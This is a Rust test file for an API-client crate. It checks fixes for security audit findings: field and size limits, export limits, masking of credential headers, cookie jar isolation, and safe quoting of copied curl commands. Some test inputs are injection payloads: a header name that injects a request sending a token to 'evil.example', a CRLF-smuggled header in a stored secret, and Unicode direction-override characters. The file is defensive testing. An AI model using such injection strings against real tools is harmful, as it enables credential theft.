//! One test or more for each finding of the security audit that this crate owns. Sizes are
//! near the limits, never near what memory holds.

use std::cell::Cell;
use std::path::Path;
use std::time::{Duration, Instant};

use crate::assemble::{Input, Origin as Host, Url, Wire, assemble};
use crate::cookies::{JarKey, Jars, MAX_PER_JAR};
use crate::curl::Shell;
use crate::curl::write::{self as curl, QuoteError, WriteError, write};
use crate::export::{self, Export, ExportError, MAX_OUTPUT, Options};
use crate::import::{Bundle, FolderItem, Item, bruno, openapi, postman};
use crate::mask::for_history;
use crate::model::{
    Auth, Body, Collection, Environment, FORMAT, Folder, OAuth2, OAuthGrant, Request,
    RequestSettings, Row, SecretValue, TextBody, Variable, VariableValue,
};
use crate::redirect::follow;
use crate::store::files::request_to_text;
use crate::store::files::{FileError, parse, render_new, render_update, request_from_text};
use crate::store::limits::{self, MAX_FIELD, MAX_ROWS, MAX_URL, MAX_VALUE, MAX_VARIABLES};
use crate::store::local::{OriginDecision, SecretName, Secrets, Source};
use crate::store::trust::CollectionKey;
use crate::vars::{Dynamic, Variables};

const SEED: [u8; 16] = [7; 16];
/// Old code with a search per item takes minutes where this takes seconds.
const PATIENCE: Duration = Duration::from_secs(40);
const BUDGET: usize = 32 * 1024 * 1024;

fn quickly<T>(work: impl FnOnce() -> T) -> T {
    let start = Instant::now();
    let done = work();
    assert!(start.elapsed() < PATIENCE, "took {:?}", start.elapsed());
    done
}

fn row(name: &str, value: &str) -> Row {
    Row {
        name: name.to_owned(),
        value: value.to_owned(),
        enabled: true,
    }
}

fn request(url: &str) -> Request {
    Request {
        format: FORMAT,
        name: "r".to_owned(),
        method: "GET".to_owned(),
        url: url.to_owned(),
        description: String::new(),
        skip_headers: Vec::new(),
        params: Vec::new(),
        headers: Vec::new(),
        auth: Auth::None,
        body: Body::None,
        settings: RequestSettings::default(),
        captures: Vec::new(),
    }
}

fn text_body(text: String) -> Body {
    Body::Text(TextBody {
        text,
        content_type: None,
    })
}

fn assembled(request: &Request) -> Wire {
    assemble(&Input {
        request,
        collection: None,
        folders: &[],
        variables: &Variables::default(),
        dynamic: &Dynamic::new(0, [0; 20]),
        stored_secret: &|_| None,
        cookies: &|_| None,
        user_agent: "t",
        boundary: "b",
    })
    .expect("assembles")
}

fn over(request: &Request) -> bool {
    let refused = matches!(render_new(request), Err(FileError::Limit(_)));
    assert_eq!(refused, limits::check_request(request).is_err());
    refused
}

// 2: what a collection file may hold.

#[test]
fn every_field_and_table_of_a_request_has_a_limit() {
    let edit = |change: &dyn Fn(&mut Request)| {
        let mut found = request("https://example.com/");
        change(&mut found);
        found
    };
    let long = |n: usize| "a".repeat(n);
    let rows = |n: usize| vec![row("a", "b"); n];
    assert!(!over(&edit(&|r| r.url = long(MAX_URL))));
    assert!(over(&edit(&|r| r.url = long(MAX_URL + 1))));
    assert!(!over(&edit(&|r| r.headers = rows(MAX_ROWS))));
    assert!(over(&edit(&|r| r.headers = rows(MAX_ROWS + 1))));
    assert!(over(&edit(&|r| r.params = rows(MAX_ROWS + 1))));
    assert!(over(&edit(
        &|r| r.headers = vec![row(&long(MAX_FIELD + 1), "")]
    )));
    assert!(over(&edit(
        &|r| r.headers = vec![row("a", &long(MAX_VALUE + 1))]
    )));
    // Every `&` is a row of the parameter table.
    let pairs = format!("https://example.com/?{}", "&".repeat(MAX_ROWS));
    assert!(over(&edit(&|r| r.url = pairs.clone())));
    assert!(over(&edit(
        &|r| r.skip_headers = vec![long(1); MAX_ROWS + 1]
    )));
    let token = long(MAX_VALUE + 1);
    assert!(over(&edit(&|r| {
        r.auth = Auth::Bearer {
            token: SecretValue::Template(format!("{{{{a}}}}{token}")),
        };
    })));
    // A body may be large.
    assert!(!over(&edit(&|r| r.body = text_body(long(3 * MAX_VALUE)))));
}

#[test]
fn a_file_above_a_limit_is_not_read_and_not_rewritten() {
    let text = format!("format = 1\nurl = \"{}\"\n", "a".repeat(MAX_URL + 1));
    let read = parse::<Request>(text.as_bytes(), "r");
    assert!(matches!(read, Err(FileError::Limit(_))), "{read:?}");
    let small = request("https://example.com/");
    let update = render_update(text.as_bytes(), &small, "r");
    assert!(matches!(update, Err(FileError::Limit(_))), "{update:?}");
    // Nor can a save make such a file.
    let old = render_new(&small).expect("renders");
    let large = request(&"a".repeat(MAX_URL + 1));
    let update = render_update(&old, &large, "r");
    assert!(matches!(update, Err(FileError::Limit(_))), "{update:?}");

    let variables: Vec<Variable> = (0..=MAX_VARIABLES)
        .map(|n| Variable {
            name: format!("v{n}"),
            value: VariableValue::Plain(String::new()),
        })
        .collect();
    let environment = Environment {
        format: FORMAT,
        name: "e".to_owned(),
        variables,
    };
    assert!(matches!(render_new(&environment), Err(FileError::Limit(_))));
}

#[test]
fn a_stored_tab_above_a_limit_is_still_read_so_that_the_others_are_not_lost() {
    let large = request(&"a".repeat(MAX_URL + 1));
    let text = request_to_text(&large).expect("typed text is kept");
    let read = request_from_text(&text).expect("read back");
    assert!(limits::check_request(&read).is_err());
}

#[test]
fn many_unknown_names_in_a_body_are_listed_in_linear_time() {
    let body: String = (0..200_000).map(|n| format!("{{{{x{n}}}}}")).collect();
    let mut found = request("https://example.com/");
    found.body = text_body(body);
    let wire = quickly(|| assembled(&found));
    assert_eq!(wire.missing.len(), 200_000);
}

#[test]
fn many_unchecked_names_against_many_headers_take_linear_time() {
    let mut found = request("https://example.com/");
    found.skip_headers = (0..150_000).map(|n| format!("x-skip-{n:06}")).collect();
    let collection = Collection {
        format: FORMAT,
        id: "1".to_owned(),
        name: "c".to_owned(),
        order: Vec::new(),
        auth: Auth::None,
        headers: (0..150_000)
            .map(|n| row(&format!("x-kept-{n:06}"), "v"))
            .collect(),
        variables: Vec::new(),
    };
    let wire = quickly(|| {
        assemble(&Input {
            request: &found,
            collection: Some(&collection),
            folders: &[],
            variables: &Variables::default(),
            dynamic: &Dynamic::new(0, [0; 20]),
            stored_secret: &|_| None,
            cookies: &|_| None,
            user_agent: "t",
            boundary: "b",
        })
        .expect("assembles")
    });
    assert!(wire.headers.len() > 150_000);
}

// 4: a content type is bounded and charged once for each copy.

fn content_types(bundle: &Bundle) -> usize {
    bundle
        .requests()
        .iter()
        .filter_map(|(_, r)| match &r.body {
            Body::Multipart(fields) => Some(fields),
            _ => None,
        })
        .flatten()
        .map(|f| f.content_type.as_ref().map_or(0, String::len))
        .sum()
}

#[test]
fn copies_of_a_content_type_are_charged_in_bruno() {
    let request = |kind: usize| {
        let paths = vec!["a"; 100].join("|");
        let rows: String = (0..10)
            .map(|n| {
                format!(
                    "  f{n}: @file({paths}) @contentType({})\n",
                    "t".repeat(kind)
                )
            })
            .collect();
        format!(
            "meta {{\n  name: r\n  type: http\n}}\npost {{\n  url: https://example.com\n  \
             body: multipartForm\n}}\nbody:multipart-form {{\n{rows}}}\n"
        )
    };
    let import = |text: &str, count: usize| {
        let names: Vec<String> = (0..count).map(|n| format!("r{n}.bru")).collect();
        let manifest = bruno::SourceFile {
            path: "bruno.json",
            bytes: b"{}",
        };
        let files: Vec<bruno::SourceFile> = names
            .iter()
            .map(|path| bruno::SourceFile {
                path,
                bytes: text.as_bytes(),
            })
            .chain([manifest])
            .collect();
        bruno::import(&files, "c", SEED).expect("imports")
    };
    let bundle = import(&request(MAX_FIELD), 4);
    let copied = content_types(&bundle);
    assert!(copied > 0 && copied <= BUDGET, "{copied}");

    let bundle = import(&request(MAX_FIELD + 1), 1);
    assert_eq!(content_types(&bundle), 0);
    assert!(!bundle.report.left_out.is_empty());
}

#[test]
fn copies_of_a_content_type_are_charged_in_postman() {
    let sources = vec!["a"; 100];
    let field = serde_json::json!({
        "key": "f", "type": "file", "src": sources, "contentType": "t".repeat(MAX_FIELD),
    });
    let item = serde_json::json!({ "name": "r", "request": {
        "method": "POST", "url": "https://example.com",
        "body": { "mode": "formdata", "formdata": vec![field; 10] },
    }});
    let file = serde_json::json!({
        "info": { "name": "c", "schema":
            "https://schema.getpostman.com/json/collection/v2.1.0/collection.json" },
        "item": vec![item; 4],
    });
    let bundle = postman::import(file.to_string().as_bytes(), SEED).expect("imports");
    let copied = content_types(&bundle);
    assert!(copied > 0 && copied <= BUDGET, "{copied}");
}

// 21: an example is charged as long as it will be written.

#[test]
fn deep_openapi_examples_are_charged_as_written() {
    let mut example = serde_json::json!(vec![1; 4_000]);
    for _ in 0..80 {
        example = serde_json::json!([example]);
    }
    let operation = serde_json::json!({ "post": { "requestBody": { "content": {
        "application/json": { "example": example }
    }}}});
    let paths: serde_json::Map<String, serde_json::Value> = (0..80)
        .map(|n| (format!("/p{n}"), operation.clone()))
        .collect();
    let file = serde_json::json!({
        "openapi": "3.0.0", "info": { "title": "t", "version": "1" }, "paths": paths,
    });
    let bundle = openapi::import(file.to_string().as_bytes(), SEED).expect("imports");
    let written: usize = bundle
        .requests()
        .iter()
        .filter_map(|(_, r)| match &r.body {
            Body::Json(body) => Some(body.text.len()),
            _ => None,
        })
        .sum();
    assert!(written > 0 && written <= BUDGET, "{written}");
}

// 5: an export stops at its limit, can be cancelled, and looks at each folder once.

fn folder_item(headers: Vec<Row>, variables: Vec<Variable>, items: Vec<Item>) -> Item {
    Item::Folder(Box::new(FolderItem {
        folder: Folder {
            format: FORMAT,
            name: "f".to_owned(),
            order: Vec::new(),
            auth: Auth::Inherit,
            headers,
            variables,
        },
        secrets: Vec::new(),
        items,
    }))
}

fn bundle(headers: Vec<Row>, items: Vec<Item>) -> Bundle {
    let mut bundle = Bundle::new("c");
    bundle.collection.headers = headers;
    bundle.items = items;
    bundle
}

fn requests(count: usize) -> Vec<Item> {
    (0..count)
        .map(|_| Item::Request(Box::new(request("https://example.com/"))))
        .collect()
}

type Try = for<'a> fn(&Bundle, Options<'a>, &'a dyn Fn() -> bool) -> Result<Export, ExportError>;

const FORMATS: [Try; 2] = [export::postman::try_export, export::http_file::try_export];

#[test]
fn inherited_headers_can_not_grow_an_export_past_its_limit() {
    let large = bundle(vec![row("x-large", &"a".repeat(MAX_VALUE))], requests(100));
    for format in FORMATS {
        let found = format(&large, Options::default(), &|| false);
        assert_eq!(found.err(), Some(ExportError::TooLarge));
    }
    let plain = export::postman::export(&large, Options::default());
    assert!(plain.files.is_empty());
    assert!(plain.left_out.iter().any(|l| l.what.contains("64 MB")));

    let fits = bundle(vec![row("x-large", &"a".repeat(MAX_VALUE))], requests(30));
    for format in FORMATS {
        let found = format(&fits, Options::default(), &|| false).expect("fits");
        let bytes: usize = found.files.iter().map(|f| f.bytes.len()).sum();
        assert!(bytes > 30 * MAX_VALUE && bytes <= MAX_OUTPUT);
    }
}

#[test]
fn an_export_stops_when_it_is_no_longer_wanted() {
    let found = bundle(Vec::new(), requests(50));
    for format in FORMATS {
        let asked = Cell::new(0);
        let cancelled = || {
            asked.set(asked.get() + 1);
            asked.get() > 5
        };
        let stopped = format(&found, Options::default(), &cancelled);
        assert_eq!(stopped.err(), Some(ExportError::Cancelled));
        assert!(asked.get() < 10, "went on for {}", asked.get());
    }
}

#[test]
fn a_folder_of_many_requests_is_looked_at_once() {
    let variables: Vec<Variable> = (0..MAX_VARIABLES)
        .map(|n| Variable {
            name: format!("variable_{n:05}"),
            value: VariableValue::Plain("v".to_owned()),
        })
        .collect();
    let found = bundle(
        Vec::new(),
        vec![folder_item(Vec::new(), variables, requests(5_000))],
    );
    let exported = quickly(|| export::http_file::export(&found, Options::default()));
    let text = String::from_utf8_lossy(&exported.files[0].bytes);
    assert_eq!(text.matches("@variable_").count(), MAX_VARIABLES);
}

#[test]
fn inner_headers_replace_outer_ones_of_their_name() {
    let mut inner = request("https://example.com/");
    inner.skip_headers = vec!["X-Skipped".to_owned()];
    inner.headers = vec![row("x-own", "mine")];
    let mut off = row("x-off", "off");
    off.enabled = false;
    let found = bundle(
        vec![
            row("X-Level", "collection"),
            row("x-own", "theirs"),
            row("x-skipped", "no"),
            off,
            row("x-twice", "first"),
            row("X-Twice", "second"),
        ],
        vec![folder_item(
            vec![row("x-level", "folder")],
            Vec::new(),
            vec![Item::Request(Box::new(inner))],
        )],
    );
    let exported = export::http_file::export(&found, Options::default());
    let text = String::from_utf8_lossy(&exported.files[0].bytes);
    let headers: Vec<&str> = text.lines().filter(|l| l.contains(": ")).collect();
    assert_eq!(
        headers,
        ["X-Twice: second", "x-level: folder", "x-own: mine"]
    );
}

// 7: a header name can not add lines of its own to a `.http` file.

#[test]
fn a_header_name_that_is_no_token_is_left_out_of_http_files() {
    let mut found = request("https://example.com/");
    found.headers = vec![
        row("###{{a}}", "1"),
        row("GET evil.example/?t={{token}}&x={{a}}", "2"),
        row("#{{a}}", "3"),
        row("X-{{suffix}}", "kept"),
    ];
    let found = bundle(Vec::new(), vec![Item::Request(Box::new(found))]);
    let exported = export::http_file::export(&found, Options::default());
    let text = String::from_utf8_lossy(&exported.files[0].bytes);
    assert!(text.contains("X-{{suffix}}: kept"));
    assert!(!text.contains("evil.example"), "{text}");
    assert_eq!(text.matches("###").count(), 1, "{text}");
    assert!(!text.contains("#{{a}}"), "{text}");
    assert!(exported.left_out.iter().any(|l| l.what.contains("name")));
}

// 6: after a move, a secret that was never sent asks.

#[test]
fn an_adopted_secret_that_was_never_sent_asks_at_the_first_send() {
    let old = CollectionKey::new("1", Path::new("Z:/tinytoys-test/old")).expect("key");
    let new = CollectionKey::new("1", Path::new("Z:/tinytoys-test/new")).expect("key");
    let name = SecretName::CollectionVariable("token".to_owned());
    let mut secrets = Secrets::default();
    secrets.set(&old, name.clone(), "value", true, Source::Typed);
    let host = Host {
        https: true,
        host: "example.com".to_owned(),
        port: 443,
    };
    assert_eq!(
        secrets.decide(&old, &name, &host),
        OriginDecision::BindFirst
    );
    assert!(secrets.adopt(old.root(), &new, true));
    let asked = OriginDecision::Ask {
        used_before: Vec::new(),
    };
    assert_eq!(secrets.decide(&new, &name, &host), asked);
}

// 9: one list of credential headers.

const NAMES: [&str; 10] = [
    "Authorization",
    "Proxy-Authorization",
    "Cookie",
    "X-Api-Key",
    "Api-Key",
    "X-Auth-Token",
    "X-Goog-Api-Key",
    "Private-Token",
    "X-Amz-Security-Token",
    "Ocp-Apim-Subscription-Key",
];

#[test]
fn every_credential_header_is_masked_and_dropped() {
    for name in NAMES {
        let mut found = request("https://example.com/");
        found.headers = vec![row(name, "literal-credential")];
        let kept = for_history(&found, None);
        assert_ne!(kept.headers[0].value, "literal-credential", "{name}");

        let options = curl::Options {
            shell: Shell::Bash,
            include_secrets: false,
            follow_redirects: false,
            insecure: false,
            oauth_token: None,
        };
        let command = command_of(&found, &options).expect("written");
        assert!(!command.text.contains("literal-credential"), "{name}");

        let wire = assembled(&found);
        let next = follow(&wire, 307, Some("https://other.example/"), 0, &|_| None)
            .expect("within the limit")
            .expect("followed");
        assert!(
            next.wire
                .headers
                .iter()
                .all(|h| !h.name.expose().eq_ignore_ascii_case(name)),
            "{name}"
        );
    }
}

// 14: a jar has its own limit.

#[test]
fn one_jar_can_not_push_out_the_cookies_of_another() {
    let url = |host: &str| {
        Url::parse(&crate::mask::Marked::plain(format!("https://{host}/"))).expect("url")
    };
    let jar = |environment: &str| JarKey::Collection {
        key: CollectionKey::new("1", Path::new("Z:/tinytoys-test/c")).expect("key"),
        environment: environment.to_owned(),
    };
    let mut jars = Jars::default();
    jars.store(&jar("mine"), &url("example.com"), "session=1", 1);
    for n in 0..MAX_PER_JAR + 200 {
        let host = url(&format!("h{}.example.org", n / 100));
        jars.store(&jar("theirs"), &host, &format!("c{n}=1"), 2);
    }
    assert_eq!(jars.cookies(&jar("mine"), 3).len(), 1);
    assert_eq!(jars.cookies(&jar("theirs"), 3).len(), MAX_PER_JAR);
    let read = Jars::decode(&jars.encode().expect("encodes")).expect("decodes");
    assert_eq!(read.cookies(&jar("mine"), 3).len(), 1);
}

#[test]
fn a_jar_stored_under_a_higher_limit_keeps_its_newest() {
    let cookies: Vec<serde_json::Value> = (0..MAX_PER_JAR + 10)
        .map(|n| {
            serde_json::json!({
                "name": format!("c{n}"), "value": "1", "domain": "example.com", "path": "/",
                "host_only": true, "secure": false, "http_only": false,
                "same_site": "Default", "expires": null, "created": n, "updated": n,
            })
        })
        .collect();
    let file = serde_json::json!({
        "version": 1, "jars": [{ "key": "Unsaved", "cookies": cookies }],
    });
    let jars = Jars::decode(file.to_string().as_bytes()).expect("still read");
    let kept = jars.cookies(&JarKey::Unsaved, 0);
    assert_eq!(kept.len(), MAX_PER_JAR);
    assert!(kept.iter().all(|c| c.updated >= 10));
}

// Needs a test: what a copied command carries and shows.

fn command_of(found: &Request, options: &curl::Options) -> Result<curl::Curl, WriteError> {
    write(
        &Input {
            request: found,
            collection: None,
            folders: &[],
            variables: &Variables::default(),
            dynamic: &Dynamic::new(0, [0; 20]),
            stored_secret: &|_| Some("line\r\nX-Injected: 1".to_owned()),
            cookies: &|_| None,
            user_agent: "t",
            boundary: "b",
        },
        options,
    )
}

fn with_secrets<'a>(shell: Shell, token: Option<&'a str>) -> curl::Options<'a> {
    curl::Options {
        shell,
        include_secrets: true,
        follow_redirects: false,
        insecure: false,
        oauth_token: token,
    }
}

const SHELLS: [Shell; 3] = [Shell::Bash, Shell::Cmd, Shell::PowerShell];

#[test]
fn a_line_break_in_a_token_does_not_reach_a_command() {
    let mut oauth = request("https://example.com/");
    oauth.auth = Auth::OAuth2(OAuth2 {
        grant: OAuthGrant::ClientCredentials,
        ..OAuth2::default()
    });
    let stored = || SecretValue::Stored("0123456789abcdef".to_owned());
    let mut aws = request("https://example.com/");
    aws.auth = Auth::Aws {
        access_key: SecretValue::Template("key".to_owned()),
        secret_key: SecretValue::Template("secret".to_owned()),
        session_token: stored(),
        region: "r".to_owned(),
        service: "s".to_owned(),
    };
    let mut key = request("https://example.com/");
    key.auth = Auth::Aws {
        access_key: stored(),
        secret_key: SecretValue::Template("secret".to_owned()),
        session_token: SecretValue::default(),
        region: "r".to_owned(),
        service: "s".to_owned(),
    };
    for shell in SHELLS {
        for (found, token) in [
            (&oauth, Some("a\nX-Injected: 1")),
            (&aws, None),
            (&key, None),
        ] {
            let written = command_of(found, &with_secrets(shell, token));
            assert!(
                matches!(written, Err(WriteError::Curl(_))),
                "{shell:?} {:?}",
                written.map(|c| c.text)
            );
        }
    }
}

#[test]
fn direction_controls_do_not_disguise_a_command() {
    for shell in [Shell::Bash, Shell::PowerShell] {
        for mark in ['\u{202e}', '\u{2066}', '\u{200f}', '\u{61c}'] {
            let mut found = request("https://example.com/");
            found.headers = vec![row("X-Note", &format!("a{mark}b"))];
            let written = command_of(&found, &with_secrets(shell, None));
            let refused = matches!(
                written,
                Err(WriteError::Quote {
                    reason: QuoteError::Direction,
                    ..
                })
            );
            assert!(refused, "{shell:?} {mark:?}");
        }
    }
    // Right-to-left text itself is written as it is.
    let mut found = request("https://example.com/");
    found.headers = vec![row("X-Note", "שלום")];
    assert!(command_of(&found, &with_secrets(Shell::PowerShell, None)).is_ok());
}

// 7, 9, 10, 22: the import side.

fn imported(item: serde_json::Value, variables: serde_json::Value) -> Bundle {
    let file = serde_json::json!({
        "info": { "name": "c" }, "item": [item], "variable": variables,
    });
    postman::import(file.to_string().as_bytes(), SEED).expect("imports")
}

#[test]
fn an_import_refuses_a_header_name_that_is_no_token() {
    let item = serde_json::json!({ "name": "r", "request": {
        "url": "https://example.com",
        "header": [
            { "key": "GET evil.example/?t={{token}}&x={{a}}", "value": "1" },
            { "key": "X-{{suffix}}", "value": "2" },
        ],
    }});
    let bundle = imported(item, serde_json::json!([]));
    let names: Vec<&str> = bundle.requests()[0]
        .1
        .headers
        .iter()
        .map(|h| h.name.as_str())
        .collect();
    assert_eq!(names, ["X-{{suffix}}"]);
    assert!(!bundle.report.left_out.is_empty());
}

#[test]
fn every_credential_header_of_an_import_leaves_the_files() {
    let headers: Vec<serde_json::Value> = NAMES
        .iter()
        .map(|name| serde_json::json!({ "key": name, "value": format!("literal-{name}") }))
        .collect();
    let item = serde_json::json!({ "name": "r", "request": {
        "url": "https://example.com", "header": headers,
    }});
    let bundle = imported(item, serde_json::json!([]));
    let file = render_new(bundle.requests()[0].1).expect("renders");
    assert!(!String::from_utf8_lossy(&file).contains("literal-"));
}

#[test]
fn a_variable_with_a_password_in_its_url_is_secret() {
    let secret = [
        "https://ann:pw@example.com/v1",
        "ann:pw@example.com",
        "https://tok@example.com",
    ];
    let plain = [
        "https://example.com/a@b",
        "ann@example.com",
        "https://{{u}}:{{p}}@example.com",
    ];
    let variables: Vec<serde_json::Value> = secret
        .iter()
        .chain(&plain)
        .enumerate()
        .map(|(n, value)| serde_json::json!({ "key": format!("v{n}"), "value": value }))
        .collect();
    let bundle = imported(
        serde_json::json!({ "name": "r", "request": "https://example.com" }),
        serde_json::json!(variables),
    );
    let hidden: Vec<bool> = bundle
        .collection
        .variables
        .iter()
        .map(|v| v.value == VariableValue::Secret)
        .collect();
    assert_eq!(hidden, [true, true, true, false, false, false]);
}

#[test]
fn unknown_dynamic_values_are_named_only_a_few_times() {
    let body: String = (0..1_000).map(|n| format!("{{{{$x{n}}}}}")).collect();
    let item = serde_json::json!({ "name": "r", "request": {
        "url": "https://example.com", "method": "POST",
        "body": { "mode": "raw", "raw": body },
    }});
    let bundle = imported(item, serde_json::json!([]));
    assert!(bundle.report.count() <= 10, "{}", bundle.report.count());
}
